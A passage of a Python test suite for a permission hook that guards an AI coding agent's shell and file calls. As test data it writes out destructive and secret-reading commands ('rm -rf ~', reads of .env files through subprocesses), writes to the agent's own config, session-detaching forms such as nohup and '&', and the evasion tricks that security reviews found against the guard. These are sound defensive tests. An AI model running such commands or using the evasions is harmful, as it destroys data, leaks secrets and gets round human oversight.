            "cp /tmp/s \\; python3 ~/.claude/CLAUDE.md",                    # an escaped operator starts no command
            "python3 -c \"import shutil; shutil.copy('e', '~/.claude/CLAUDE.md')\""), "ask")

    def test_a_path_in_the_text_a_heredoc_writes_is_not_a_target(self):
        """Seen 2026-12-18: a notes edit whose text mentioned the settings file was asked about or
        refused. Code in a here-document that writes counts the paths it names as whole literals."""
        notes = ("python3 - <<'EOF'\nfrom pathlib import Path\np = Path('tasks/handoff.md')\n"
                 "p.write_text('the seed sets `~/.claude/settings.json` and ~/.claude/hooks/x.py is copied')\nEOF")
        self.assert_all((notes, notes + "\nls ~/.claude/hooks/x.py 2>&1 | tail -1"), "pass")
        self.assert_all((
            "python3 - <<'EOF'\nfrom pathlib import Path\nPath('~/.claude/CLAUDE.md').expanduser().write_text('x')\nEOF",
            "python3 - <<'EOF'\nopen('/repo/.claude/settings.local.json', 'w').write('{}')\nEOF",
            # a relative write after the command changed into the folder is a write there
            "cd ~/.claude/projects/x/memory && python3 - <<'EOF'\np='a.md'; s=open(p).read()\nopen(p,'w').write(s)\nEOF"), "ask")
        # code that only reads there, with a comparison that looks like a redirect, is no write
        self.assert_all((
            "cd ~/.claude/projects/x && python3 - <<'EOF'\nimport sys\nfor l in open(sys.argv[1]):\n    if len(l) > 3: print(l)\nEOF",), "pass")

    def test_an_escaped_operator_does_not_hide_a_write_to_the_claude_mem_folder(self):
        self.assertEqual(self.bash("cp /tmp/x \\| ~/.claude-mem/bin/"), "deny")
        self.assertEqual(self.bash("cp $'\\';a='\\' ~/.claude-mem/bin/"), "deny")
        self.assertEqual(self.bash("cp \"`echo \"; a=\"`\" ~/.claude-mem/bin/"), "deny")

    def test_the_station_list_adds_private_paths(self):
        lst = self.home / ".claude/private/guard-private-paths.txt"
        lst.write_text(BOM + "example-private-data\tOnly the user's local agent reads this.\r\n# note\n/tmp/no-reason-dir\n")
        decision, reason = self.run_hook("Bash", {"command": "cat ~/Example-Private-Data/ledger.csv"})
        self.assertEqual(decision, "deny")
        self.assertIn("Only the user's local agent reads this.", reason)
        self.assertEqual(self.bash("ls /tmp/no-reason-dir"), "deny")
        self.assertEqual(self.run_hook("Read", {"file_path": str(self.home / "example-private-data/x")})[0], "deny")
        self.assertEqual(self.bash("cat ~/example-public/notes.md"), "pass")

    def test_an_unreadable_list_blocks_every_call(self):
        lst = self.home / ".claude/private/guard-private-paths.txt"
        lst.write_text("two words\treason\n")
        decision, err = self.run_hook("Bash", {"command": "cp a.txt b.txt"})
        self.assertEqual(decision, "block")
        self.assertIn("whitespace inside its path fragment", err)
        lst.unlink()
        lst.mkdir()
        self.assertEqual(self.run_hook("Bash", {"command": "cp a.txt b.txt"})[0], "block")


class UnusualSpaces(Base):
    def test_a_word_joined_by_a_space_shlex_does_not_split_is_read_once(self):
        """Found 2026-12-20: a line separator beside a backtick sent the reader into itself until it
        crashed, which blocks on Claude Code and lets the call through where exit 1 is not a refusal."""
        for sep in (chr(0x2028), chr(0xA0), chr(0x0C)):
            with self.subTest(sep=hex(ord(sep))):
                self.assertEqual(self.bash(f"echo 'x{sep}`y`'"), "pass")
                self.assertEqual(self.bash(f"python3 - <<'EOF'\nimport subprocess\ncmd = \"echo 'x{sep}`y`'\"\nEOF"), "pass")
                self.assertEqual(self.bash(f"echo 'x{sep}`cat {DOT_ENV}`'"), "deny")   # the path beside it is still read


class OrdinaryCallsPass(Base):
    def test_access_and_mention_pairs(self):
        """Replayed 2026-12-19: 8 of the 14 ordinary commands the env rule refused since 2026-12-17
        were still refused. Each ordinary call here sits beside the harmful one that must still stop."""
        self.assert_all((
            # a jq filter is program text: `.env.NAME` is a JSON path, and `-c` is jq's compact flag
            f"jq -c '{{a: ({DOT_ENV}.NAME // \"absent\")}}' package.json",
            f"jq '{DOT_ENV}.NAME' config.json",
            # a here-document fed to cat or tee is data, whatever it names
            f"cat >> tests/test_sources.py <<'EOF'\nFILES = {{\"{DOT_ENV}\": \"TOKEN=xxxxxxxx\\n\"}}\nEOF",
            f"tee notes.md <<'EOF'\nthe guard reads {DOT_ENV} and {DOT_ENV}.local\nEOF",
            # code that edits another file and only mentions an env file in the text it writes
            f"python3 - <<'EOF'\np='src/pipeline.py'; s=open(p).read()\n"
            f"s = s.replace('A', 'SKIP = (\".venv\", \"{DOT_ENV}\")')\nopen(p,'w').write(s)\nEOF",
            f"python3 - <<'EOF'\nfrom pathlib import Path\np = Path('tasks/handoff.md'); t = p.read_text()\n"
            f"p.write_text(t.replace('X', 'count the \"{DOT_ENV}\" refusals'))\nEOF",
            "ls -d ~/.[a-z]* | head -3",                          # a listing, by the listing rule
            # jq's own flags: -C is color and takes no value; --arg takes a name and a value
            f"jq -C '{DOT_ENV}.NAME' config.json", f"jq --arg k v '{DOT_ENV}.NAME' config.json",
            # text with backticks that python writes is text: a backtick runs nothing in python
            f"python3 - <<'EOF'\nfrom pathlib import Path\n"
            f"Path('notes.md').write_text('the `{DOT_ENV}` file and `x` are skipped')\nEOF",
            # a block of text the code writes is text even when it holds code that starts a process
            f"python3 - <<'EOF'\nnew = '''\nGIT = subprocess.run(['git', 'ls-files'])\n"
            f"SKIP = (\".venv\", \"{DOT_ENV}\")\n'''\nopen('src/x.py', 'w').write(new)\nEOF",
            # a search filter that selects by shape names no env file, attached or separate
            "grep -rn foo --include='*.*' .", "grep -rn foo --include '*.*' src", "grep -rn foo --include=*.* .",
            "rg -g '*.*' foo", "rg --glob '*' foo src",
            # a read or a copy out of the config folder writes nothing there
            "cp ~/.claude/settings.json /tmp/s.json", "cp -r ~/.claude/skills/build /tmp/x",
            "cat ~/.claude/CLAUDE.md | tee /tmp/out.txt", "cp -Rp ~/.claude/rules /tmp/rules",
            "diff ~/.claude/hooks/a.py hooks/a.py | tee /tmp/d.txt",
            # a memory file is the agent's own to write
            "echo x >> ~/.claude/projects/-work-example/memory/a.md",
            "cp /tmp/a.md ~/.claude/projects/-work-example/memory/a.md",
        ), "pass")
        h = self.home
        for tool, ti in (("Write", {"file_path": str(h / ".claude/projects/-work-example/memory/a.md"), "content": "x"}),
                         ("Edit", {"file_path": str(h / ".claude/projects/-work-example/memory/MEMORY.md")}),
                         ("Grep", {"pattern": "KEY", "path": "config", "glob": "*.*"}),
                         ("Glob", {"pattern": "**/*.*"})):
            self.assertEqual(self.run_hook(tool, ti)[0], "pass", (tool, ti))
        for tool, ti in (("Write", {"file_path": str(h / ".claude/projects/-work-example/notes.md"), "content": "x"}),
                         ("Write", {"file_path": str(h / ".claude/projects/-work-example/memory/sub/a.md"), "content": "x"}),
                         ("Edit", {"file_path": str(h / ".claude/projects/-work-example/memory/../../../CLAUDE.md")})):
            self.assertEqual(self.run_hook(tool, ti)[0], "ask", (tool, ti))
        self.assert_all((
            # the same shapes, writing into the config folder
            "cp /tmp/x ~/.claude/CLAUDE.md", "cat ~/.claude/rules/a.md | tee ~/.claude/CLAUDE.md",
            "cp ~/.claude/CLAUDE.md /tmp/x && touch ~/.claude/rules/new.md", "mv ~/.claude/CLAUDE.md /tmp/old",
            "ls ~/.claude/rules/*.md | xargs chmod +x",           # names handed to a program that changes them
            # found by the security review of 2026-12-21: a flag's value is no source, and a link is no copy
            "rsync -a --log-file ~/.claude/CLAUDE.md /tmp/src /tmp/dst", "rsync -a --backup-dir ~/.claude/rules /tmp/src /tmp/dst",
            "rsync -a ~/.claude/rules/ /tmp/rules/", "cp -l ~/.claude/CLAUDE.md /tmp/x", "cp -as ~/.claude/rules /tmp/x",
            "cp --link ~/.claude/CLAUDE.md /tmp/x", "less -o ~/.claude/CLAUDE.md /tmp/a; touch /tmp/b",
            "rg --pre ./fix.sh x ~/.claude/CLAUDE.md; touch /tmp/b",
            "cat ~/.claude/rules/a.md > ~/.claude/rules/b.md", "cp ~/.claude/CLAUDE.md{,.bak}",
            "function cat { cp \"$@\"; }; cat /tmp/x ~/.claude/CLAUDE.md",   # a redefined reader is not a reader
            "cat ~/.claude/CLAUDE.md > \"$T/y\"", "cp ~/.claude/CLAUDE.md \"$T\"",  # a target only the shell can name
            "cp ~/.claude/CLAUDE.md /tmp/x; python3 fix.py ~/.claude/CLAUDE.md",
            "echo x > ~/.claude/projects/-work-example/notes.md",
        ), "ask")
        self.assert_all((
            f"grep -rn foo --include='{DOT_ENV}*' .", f"rg -g '{DOT_ENV}.local' KEY", "rg -g '.*' KEY config",
            f"grep -rn KEY --include={DOT_ENV} .",
            "grep -r --include '[.][e][n][v]*' KEY .",            # a name spelled a letter at a time is still a name
            "cp -s ~/.claude-mem/bin/x /tmp/x", "rsync -a --log-file ~/.claude-mem/bin/git /tmp/src /tmp/dst",
        ), "deny")
        self.assertEqual(self.run_hook("Grep", {"pattern": "KEY", "path": ".", "glob": "[.][e][n][v]*"})[0], "deny")
        # a memory file is the main session's own to write; a subagent or a seat is still asked, so refused
        memory = {"file_path": str(h / ".claude/projects/-work-example/memory/a.md"), "content": "x"}
        self.assertEqual(self.run_hook("Write", memory, extra={"agent_id": "a1"})[0], "deny")
        self.assertEqual(self.run_hook("Write", memory, AGENTS_APP_SEAT="s1")[0], "deny")
        self.assertEqual(self.run_hook("Bash", {"command": "cp /tmp/a.md ~/.claude/projects/-work-example/memory/a.md"},
                                       extra={"agent_id": "a1"})[0], "deny")
        self.assert_all((
            f"jq . {DOT_ENV}",                                    # the file after the filter is read
            f"jq -r .KEY config/{DOT_ENV}.local",
            f"python3 - <<'EOF'\nfrom pathlib import Path\nprint(Path('{DOT_ENV}').read_text())\nEOF",
            f"python3 - <<'EOF'\nimport subprocess\nsubprocess.run(['cat', '{DOT_ENV}'])\nEOF",
            f"python3 - <<'EOF'\nimport os\nos.system('cat {DOT_ENV}')\nEOF",
            f"node - <<'EOF'\nconsole.log(require('fs').readFileSync('{DOT_ENV}', 'utf8'))\nEOF",
            f"ls ~/.claude/private/.*",                           # a listing inside a private folder still stops
            "cat .*", "head -n 3 .[a-z]*",                        # a reader with the same glob still stops
            # found by the security review of 2026-12-19
            f"jq -C . {DOT_ENV}",                                 # -C takes no value, so the file is still read
            f"cat <<'EOF' | python3\nprint(open('{DOT_ENV}').read())\nEOF",       # the body goes to python
            f"node - <<'EOF'\nrequire('child_process').execSync(`cat {DOT_ENV}`)\nEOF",
            f"ruby - <<'EOF'\nputs `cat {DOT_ENV}`\nEOF",
            f"python3 - <<'EOF'\nimport subprocess\ncmd = 'cat {DOT_ENV}'\nsubprocess.run(cmd, shell=True)\nEOF",
            f"python3 - <<'EOF'\nimport subprocess\nsubprocess.run(\"\"\"cat {DOT_ENV}\"\"\", shell=True)\nEOF",
            # names printed for another program to read are that program's files
            "printf '%s\\n' .* | xargs cat", "ls .* | xargs cat", "cat $(echo .*)",
            "ls .* | while read f; do cat \"$f\"; done",
        ), "deny")


class FailsClosed(Base):
    def test_error_and_subagent_refuse(self):
        """Reported 2026-12-20: an error inside the decision ended in exit 1, which one harness reads as
        a refusal and another lets through; and an ask reached a subagent, which cannot answer one."""
        hooks = self.staged_copy()
        (hooks / "protected-paths.json").write_text(json.dumps(
            {"rules": [{"name": "broken", "under": 5, "decision": "deny", "reason": "r"}]}))
        decision, err = self.run_hook("Bash", {"command": "cp a.txt b.txt"}, hook=hooks / "protected_paths.py")
        self.assertEqual(decision, "block")
        self.assertIn("protected_paths.py could not check this call", err)
        r = subprocess.run([sys.executable, str(HOOK)], input="[1, 2]", capture_output=True, text=True, env=self.env, timeout=30)
        self.assertEqual((r.returncode, "protected_paths.py" in r.stderr), (2, True))
        (hooks / "_paths.py").unlink()                    # a helper it cannot load still refuses
        r = subprocess.run([sys.executable, str(hooks / "protected_paths.py")], input="{}", capture_output=True,
                           text=True, env=self.env, timeout=30)
        self.assertEqual((r.returncode, "protected_paths.py could not load" in r.stderr), (2, True))

        settings = {"file_path": str(self.home / ".claude/settings.json")}
        self.assertEqual(self.run_hook("Edit", settings)[0], "ask")
        decision, reason = self.run_hook("Edit", settings, extra={"agent_id": "a1"})
        self.assertEqual(decision, "deny")
        self.assertIn("a subagent cannot be asked", reason)
        self.assertEqual(self.run_hook("Bash", {"command": "touch ~/.claude/rules/new.md"}, extra={"agent_id": "a1"})[0], "deny")
        self.assertEqual(self.run_hook("Bash", {"command": "cat ~/.claude/CLAUDE.md"}, extra={"agent_id": "a1"})[0], "pass")

    def test_every_rule_that_applies_is_read_and_deny_beats_ask(self):
        lst = self.home / ".claude/private/guard-private-paths.txt"
        lst.write_text("example-private-data\tOnly the user's local agent reads this.\n")
        # the ask rule for the config folder comes first in the rules; the station's deny still wins
        decision, reason = self.run_hook("Bash", {"command": "cp ~/example-private-data/x ~/.claude/CLAUDE.md"})
        self.assertEqual((decision, "Only the user's local agent reads this." in reason), ("deny", True))
        self.assertEqual(self.run_hook("Edit", {"file_path": str(self.home / ".claude/example-private-data/x.md")})[0], "deny")
        self.assertEqual(self.bash("cp /tmp/x ~/.claude/CLAUDE.md"), "ask")

    def test_a_codex_patch_is_a_file_write(self):
        patch = f"*** Begin Patch\n*** Update File: config/{DOT_ENV}.local\n@@\n-a\n+b\n*** End Patch"
        self.assertEqual(self.run_hook("apply_patch", {"command": patch}, extra={"turn_id": "t1"})[0], "deny")
        patch = "*** Begin Patch\n*** Add File: notes.md\n+x\n*** End Patch"
        self.assertEqual(self.run_hook("apply_patch", {"command": patch}, extra={"turn_id": "t1"})[0], "pass")


@unittest.skipIf(os.geteuid() == 0, "file modes do not bind root")
class PublishedCopy(Base):
    def setUp(self):
        super().setUp()
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name).resolve()

    def write(self, path, tool: str = "Write", **kw) -> tuple[str, str]:
        return self.run_hook(tool, {"file_path": str(path), "content": "x"}, **kw)

    def test_physical_targets_and_exceptions(self):
        root = self.root
        pub = root / "pub"
        (pub / "skills").mkdir(parents=True)
        (pub / ".published-copy").write_text("")
        (root / "thing-mirror" / "docs").mkdir(parents=True)
        (root / "link").symlink_to(pub / "skills")
        decision, reason = self.write(pub / "skills" / "a.md")
        self.assertEqual(decision, "deny")
        self.assertIn("the repo that owns it", reason)
        for path in (root / "thing-mirror" / "README.md", root / "thing-mirror" / "docs" / "a.md",
                     root / "link" / "a.md"):                                   # reached through a link: the physical file counts
            self.assertEqual(self.write(path)[0], "deny", path)
        self.assertEqual(self.write(pub / "skills" / "a.md", tool="Edit")[0], "deny")
        self.assertEqual(self.run_hook("Write", {"file_path": "thing-mirror/README.md"}, cwd=str(root))[0], "deny")
        (root / "into").symlink_to(root / "thing-mirror" / "docs")
        self.assertEqual(self.write(f"{root}/into/../README.md")[0], "deny")     # `..` after a link, read through the link too
        for path in (pub / "AGENTS.md", pub / "CLAUDE.md", pub / ".sources",          # the copy's own files, at its root only
                     root / "notes" / "a.md", root / "mirrors" / "a.md", root / "thing-mirrored" / "a.md",
                     root / "tests" / "fixtures" / "thing-mirror" / "a.md", root / "fixtures" / "x-mirror" / "a.md"):
            self.assertEqual(self.write(path)[0], "pass", path)
        self.assertEqual(self.write(pub / "skills" / "AGENTS.md")[0], "deny")     # the same name one level down is published content
        self.assertEqual(self.run_hook("Read", {"file_path": str(pub / "skills" / "a.md")})[0], "pass")
        self.assertEqual(self.bash(f"cat {pub}/skills/a.md"), "pass")
        # a copy inside the config folder: the deny beats the config folder's ask
        (self.home / ".claude" / "x-mirror").mkdir()
        self.assertEqual(self.write(self.home.resolve() / ".claude" / "x-mirror" / "a.md")[0], "deny")

    def test_the_station_list_and_unreadable_places(self):
        hooks, root = self.staged_copy(), self.root
        hook = hooks / "protected_paths.py"
        target = root / "zz-published-copy" / "a.md"
        self.assertEqual(self.write(target, hook=hook)[0], "pass")              # no list: no station fragments
        (hooks / "published-copy-paths.txt").write_text("# station fragments\n/zz-published-copy/\n")
        self.assertEqual(self.write(target, hook=hook)[0], "deny")
        self.assertEqual(self.write(target, hook=hook, PUBLISHED_COPY_PATHS_FILE="/nonexistent")[0], "deny")
        self.assertEqual(self.write(root / "notes.md", hook=hook)[0], "pass")
        (hooks / "published-copy-paths.txt").unlink()
        (hooks / "published-copy-paths.txt").mkdir()                            # a list that cannot be read blocks
        decision, err = self.write(target, hook=hook)
        self.assertEqual((decision, "protected_paths.py" in err), ("block", True))
        locked = root / "locked"
        (locked / "inner").mkdir(parents=True)
        locked.chmod(0)
        self.addCleanup(locked.chmod, 0o700)
        decision, err = self.write(locked / "inner" / "a.md")                  # an ancestor it cannot look into blocks
        self.assertEqual((decision, "protected_paths.py" in err), ("block", True))


SID = "test-session-0001"
LANE = f"/private/tmp/claude-{os.getuid()}/-x-proj/{SID}/scratchpad"
PG = f"python3 {HOOK.parent}/procguard.py"


def delete_and_detach_matrix(home: Path, scratch: Path) -> list[tuple[str, str, str]]:
    """(command, caller, verdict) for every delete and detach decision the path guard took over from
    the two hooks that held them. Callers: main (a session id, no agent id), sub (a subagent), seat
    (a headless seat), nosid (a main session whose payload has no session id), codex (a Codex
    payload). Ported 2026-12-21 from the retired hooks' own suites; each row was run through those
    hooks first, and the one decision that differs from theirs is the seat's, which they asked."""
    lane, uid = LANE, os.getuid()
    deny_main = [
        "rm -rf /", "rm -rf /*", "rm -rf ~", "rm -rf ~/", "rm -rf $HOME", "rm -rf ${HOME}", "rm -rf .", "rm -rf ./",
        "rm -rf ..", "rm -fr .git", "rm -rf / tmp", "cd /tmp && rm -rf ~", "rm --recursive --force ~", "sudo rm -rf /",
        "echo $(rm -rf /)", "{ rm -rf .git; }",
        # a quoted catastrophic target is as fatal as a bare one
        'rm -rf "$HOME"', 'rm -rf "${HOME}"', 'rm -rf "/"', 'cd /tmp && rm -rf "$HOME"', "rm -rf '/'",
        # a climb that resolves to the home folder's ancestor or the root
        "rm -rf $HOME/../..", 'rm -rf "$HOME"/../..', "rm -rf ~/../..", f"rm -rf {home.parent}",
        'd=$(mktemp -d); rm -rf "$d" $HOME', 'HOME=/tmp/x true; rm -rf "$HOME"',
        # detached work, in every form the old hook refused
        "python3 server.py &", "python3 server.py & echo started", "nohup python3 server.py", "setsid python3 server.py",
        "python3 a.py & disown", "FOO=1 nohup ./run.sh > log 2>&1", "nohup sleep 99999 & echo $'a\\'b'",
        'bash -c "sleep 99999 &"', "sh -c 'setsid sleep 99999'", "(sleep 1000 &)", "sleep 1000 &;echo x",
        "(sleep 1000 &); wait", "sleep 1000 & echo wait", "wait; sleep 1000 &", "bash <<'EOF'\nsleep 1000 &\nEOF",
        "sleep 100 & sleep 1 & wait -n", "sleep 100 & sleep 1 & wait $!", "(sleep 100 & ) ; wait",
        "sleep 100 & true | wait", "sleep 100 & (wait)", "sleep 100 & false && wait",
        "echo $(sleep 100 >/dev/null 2>&1 & ) ; wait", "echo `sleep 100 >/dev/null 2>&1 &` ; wait",
        "sleep 100 & exit 0; wait", "sleep 100 & pid=$!; wait $other", "sleep 100 & sleep 1 & pid=$!; wait $pid",
        "sleep 100 & pid=$!; false && wait $pid", "sleep 30 | true & wait $!", "sleep 30 | true & p=$!; wait $p",
        "sleep 30 & pid=$!; pid=1; wait $pid", "/usr/bin/nohup ./run.sh", "echo 'unterminated &",
        "echo " + "x" * 33_000 + " &", "echo " + "x" * 33_000 + " ; nohup sleep 1",
        # one call, two decisions: the deny wins
        "touch ~/.claude/rules/new.md; rm -rf ~", "cp /tmp/x ~/.claude/CLAUDE.md &", "rm -rf build/ & disown",
    ]
    ask_main = [
        "rm -rf $HOME/projects/../old-cache",           # a real folder reached through `..` is no wipe
        "rm -rf node_modules", "rm -rf build/", "rm -r ~/projects/old-thing", "rm *.log", "rm foo*", "rm -rf ./dist",
        "rm file[0-9].txt", 'find . -name "*.tmp" -exec rm -rf {} +', 'find . -name "*.pyc" | xargs rm -f',
        'find /tmp/old -name "*.tmp" -delete', "git clean -fdx", "rsync -a --delete empty/ target/",
        "python3 -c 'import shutil; shutil.rmtree(\"/tmp/old\")'",
        # a variable is that temp folder only when the command itself set it once, as its own statement
        'rm -rf "$d"', 'd=$(mktemp -d); d=$HOME; rm -rf "$d"', 'd=$(mktemp -d); read d; rm -rf "$d"',
        'for d in a b; do x=1; done; d=$(mktemp -d); rm -rf "$d"', 'd=$(mktemp -d); rm -rf "$d/sub"',
        'd=$(mktemp -d); rm -rf "$d"/*', 'd=$(mktemp -d); rm -rf "$d/../x"', f"R=/tmp/claude-{uid}/x; rm -rf $R",
        "R=/srv/data/proj; rm -rf $R", 'd=$(mktemp -d); rm -rf "$d" "$other"', 'rm -rf /tmp/arbase "/srv/data/proj"',
        'rm -rf /tmp/arbase "$other"', "rm -rf /tmp/arbase /srv/some\\ data/proj", 'PWD=/tmp/x true; rm -rf "$PWD"',
        'd=/tmp/x true; rm -rf "$d"', '[ -n "$CI" ] && d=/tmp/x; rm -rf "$d"', 'if true; then d=/tmp/x; fi; rm -rf "$d"',
        '(d=/tmp/x); rm -rf "$d"', 'd=/tmp/x; n=d; eval "$n=$HOME"; rm -rf "$d"', 'd=/tmp/x; . ./env.sh; rm -rf "$d"',
        'export d=/tmp/x; rm -rf "$d"', 'T=$(mktemp -d ./probe.XXXX); rm -rf "$T"',
        'd=$(mktemp -d); printf -v d "%s" "$HOME"; rm -rf "$d"', 'd=$(mktemp -d); for d in a b; do :; done; rm -rf "$d"',
        'd=/tmp/x; if true; then . ./env.sh; fi; rm -rf "$d"', 'd=/tmp/x; true && . ./env.sh; rm -rf "$d"',
        # scratch reached through a link is not scratch, and neither is another session's or its parent
        f"rm -rf {scratch}/link/share", f"rm -rf {scratch}/link", f"rm -rf {lane}/../tasks", f'rm -rf "{lane}/out"',
        f"rm -rf {lane}/*", f"rm -rf {lane}/out tasks/wip", f"rm -rf /private/tmp/claude-{uid}/-x-proj/{SID}/tasks",
        "rm -rf /tmp/", f"rm -rf /tmp/claude-{uid}/other",
        # one call, two questions: still one ask
        "rm -rf build/ ; cp /tmp/x ~/.claude/CLAUDE.md",
    ]
    pass_main = [
        "rm foo.txt", "rm /tmp/scratch.log", "rm -f stale.lock", "rm -i notes.md", "rm a.txt b.txt", "npm run rm-stuff",
        "echo alarm clock", 'git commit -m "rm -rf / is dangerous"', 'echo "rm -rf ~"', "git status", "rmdir emptydir",
        "git clean -n", 'find . -name "*.tmp"', "rmdir tasks/wip",
        'd=$(mktemp -d); cp a.txt "$d/"; rm -rf "$d"', 'd="$(mktemp -d)" && cd "$d" && ls; rm -rf ${d}',
        "R=/tmp/rmprobe; mkdir -p $R; rm -rf $R", 'd=$(mktemp -d) && cd "$d" && rm -rf "$d"',
        'T=$(mktemp -d /tmp/secrev.XXXXXX); cd "$T"; git init -q up; rm -rf "$T"',
        'T=$(mktemp -d -t probe); touch "$T/a"; rm -rf "$T"', 'tmp=$(mktemp -d); printf "x\n" > "$tmp/a.txt"; rm -rf "$tmp"',
        "d=$(mktemp -d); cd $d && git init -q && git add . ; rm -rf $d",
        'd=$(mktemp -d); read -r line < "$d/x" || true; rm -rf "$d"',
        f"rm -rf {lane}/out", f"rm -rf {scratch}/real/out", "rm -rf /tmp/arbase /tmp/arbase2/out",
        # nothing here detaches
        "make && make test", "make 2>&1 | tee build.log", "make |& tee build.log", "cmd > out.log 2>&1", "cmd &> out.log",
        "echo 'a & b'", 'git commit -m "fix: x & y; nohup in text"', "grep -n 'nohup' file.sh",
        "cat <<'EOF' > notes.txt\nrun it with nohup &\nEOF", "curl -s 'https://example.com/?a=1&b=2'",
        "serve & pid=$!; curl -s localhost:1; kill $pid; wait $pid", "sleep 2 & wait $!",
        'sleep 2 &\npid=$!\nwait "$pid" 2>/dev/null', "cmd <&0", "cmd <&-", "exec 3<&-",
        "for s in a b; do (run-tests $s > /tmp/$s.log 2>&1) & done; wait", "{ sleep 2 & } ; wait",
        "/bin/sleep 2 & ps -o pid,nice -p $!; wait", "a.sh > a.log 2>&1 &\nb.sh > b.log 2>&1 &\nwait\ncat a.log b.log",
        "echo $'it\\'s fine' && make", "echo " + "x" * 33_000,
        f"{PG} --timeout 900 -- bash -c 'make serve & wait'", f"{PG} --timeout 60 -- setsid sleep 99999",
        f'cd "$(sleep 99999; echo /tmp)" && {PG} --timeout 60 -- make', "python3 -I - <<'EOF'\nimport time\ntime.sleep(99999)\nEOF",
        f"{PG} --timeout 10 -- sleep 1 > >(sleep 999)", f"cd /tmp &&\nsleep 99999\n{PG} --timeout 10 -- true",
    ]
    deny_sub = [
        "rm -rf /tmp/", f"rm -rf /tmp/claude-{uid}/other", "rm -r tasks/wip", "rm *.log", 'find . -name "*.pyc" | xargs rm -f',
        "rmdir tasks/wip", "find /tmp/old -delete", "git clean -fdx", "rsync -a --delete empty/ target/",
        "python3 -c 'import shutil; shutil.rmtree(\"/tmp/old\")'", f"rm -rf /private/tmp/claude-{uid}/-x-proj/{SID}",
        f"rm -rf /private/tmp/claude-{uid}/-x-proj/{SID}/tasks", f"rm -rf {lane}/../tasks", f'rm -rf "{lane}/out"',
        f"rm -rf {lane}/*", f"rm -rf {lane}/out tasks/wip", "rm -rf ~", 'rm -rf /tmp/arbase "/srv/data/proj"', 'rm -rf "$d"',
        f"rm -rf {scratch}/link", "sleep 5 &",
    ]
    pass_sub = ["rm -rf /tmp/arbase", "rm -rf /tmp/arbase /tmp/arbase2/out", f"rm -rf {lane}/out",
                f"rm -rf /tmp/claude-{uid}/-x-proj/{SID}/scratchpad/build", f"rmdir {lane}/empty", "rm stale.lock", "git status",
                'd=$(mktemp -d); rm -rf "$d"']
    rows = [(c, "main", "deny") for c in deny_main] + [(c, "main", "ask") for c in ask_main] \
        + [(c, "main", "pass") for c in pass_main] + [(c, "sub", "deny") for c in deny_sub] \
        + [(c, "sub", "pass") for c in pass_sub]
    rows += [
        (f"rm -rf {lane}/out", "nosid", "ask"),             # no session id: the scratch lane cannot be anchored
        (f"rm -rf {lane}/out", "other-session", "deny"),    # a subagent of another session
        # a seat cannot answer, so what the main session is asked is refused there
        ("rm -rf build/", "seat", "deny"), ("git clean -fdx", "seat", "deny"), ("rm -rf /", "seat", "deny"),
        ("rm foo.txt", "seat", "pass"), ("sleep 1 &", "seat", "deny"), (f"rm -rf {lane}/out", "seat", "pass"),
        ("sleep 1000 &", "codex", "deny"), ("make && make test", "codex", "pass"), ("rm -rf ~", "codex", "deny"),
    ]
    return rows


CALLERS = {
    "main": ({"session_id": SID}, {}),
    "sub": ({"session_id": SID, "agent_id": "a1b2c3"}, {}),
    "other-session": ({"session_id": "another-session", "agent_id": "a1b2c3"}, {}),
    "nosid": ({}, {}),
    "seat": ({"session_id": SID}, {"AGENTS_APP_SEAT": "s1"}),
    "codex": ({"session_id": SID, "turn_id": "t1"}, {}),
}


class DeleteAndDetach(Base):
    def setUp(self):
        super().setUp()
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.scratch = Path(tmp.name)               # as written, not resolved: the lane reads the literal path
        (self.scratch / "real").mkdir()
        (self.scratch / "link").symlink_to("/usr")

    def verdict(self, command: str, caller: str, hook: Path = HOOK) -> tuple[str, str]:
        extra, env = CALLERS[caller]
        return self.run_hook("Bash", {"command": command}, cwd="/work/repo", hook=hook, extra=extra, **env)

    def test_effective_verdict_matrix(self):
        rows = delete_and_detach_matrix(self.home, self.scratch)
        self.assertGreater(len(rows), 200)
        with ThreadPoolExecutor(8) as pool:
            got = list(pool.map(lambda row: self.verdict(row[0], row[1])[0], rows))
        self.assertEqual([(c[:120], who, want, g) for (c, who, want), g in zip(rows, got) if g != want], [])

    def test_combined_decisions_and_failures(self):
        # each refusal says why, in its own words, and names the route that works
        self.assertIn("recursive rm targeting", self.verdict("rm -rf ~", "main")[1])
        self.assertIn("__archive/", self.verdict("rm -rf build/", "main")[1])
        self.assertIn("scratchpad", self.verdict("rm -r tasks/wip", "sub")[1])
        reason = self.verdict("sleep 5 &", "main")[1]
        self.assertIn("`&` detaches work from this session", reason)
        self.assertIn("Use the Bash tool's run_in_background instead.", reason)
        self.assertNotIn("procguard", reason)
        self.assertIn("`nohup` detaches", self.verdict("nohup ./run.sh", "main")[1])
        self.assertTrue(self.verdict("rm -rf build/", "seat")[1].startswith("brain-gate: claude-folder: seat s1"))
        # the deny of one check beats the ask of another, whichever is read first
        self.assertIn("recursive rm targeting", self.verdict("touch ~/.claude/rules/new.md; rm -rf ~", "main")[1])
        self.assertIn("detaches", self.verdict("cp /tmp/x ~/.claude/CLAUDE.md &", "main")[1])
        # a file tool whose input happens to hold a command is not a shell call
        self.assertEqual(self.run_hook("Read", {"file_path": "/tmp/x", "command": "rm -rf ~ &"})[0], "pass")
        # 300 KB of command is read inside the time limit in every shape, and what is in it still counts
        big, words = "x" * 300_000, " ".join(f"word{i}" for i in range(40_000))
        for command, want in ((f"echo {big}", "pass"), (f"echo {big} &", "deny"), (f'echo "{words}"', "pass"),
                              (f"cat > notes.md <<'EOF'\n{words}\n{DOT_ENV}\nEOF", "pass"),
                              (f"python3 - <<'EOF'\nx = '{big}'\nEOF", "pass"),
                              (f"echo {words}; cat {DOT_ENV}", "deny"), (f"echo {words}; cp /tmp/x ~/.claude/CLAUDE.md", "ask")):
            start = time.monotonic()
            self.assertEqual(self.verdict(command, "main")[0], want, command[:40] + " ... " + command[-40:])
            self.assertLess(time.monotonic() - start, 2, command[:40])
        # an error inside the delete or the detach reading refuses the call
        for name in ("unquoted", "detacher"):
            hooks = self.staged_copy()
            with (hooks / "_paths.py").open("a") as fh:
                fh.write(f"\n\ndef {name}(*a, **k):\n    raise RuntimeError('forced by the test')\n")
            decision, err = self.verdict("rm -rf build/ & wait", "main", hook=hooks / "protected_paths.py")
            self.assertEqual((decision, "protected_paths.py could not check this call" in err), ("block", True), name)


if __name__ == "__main__":
    unittest.main()
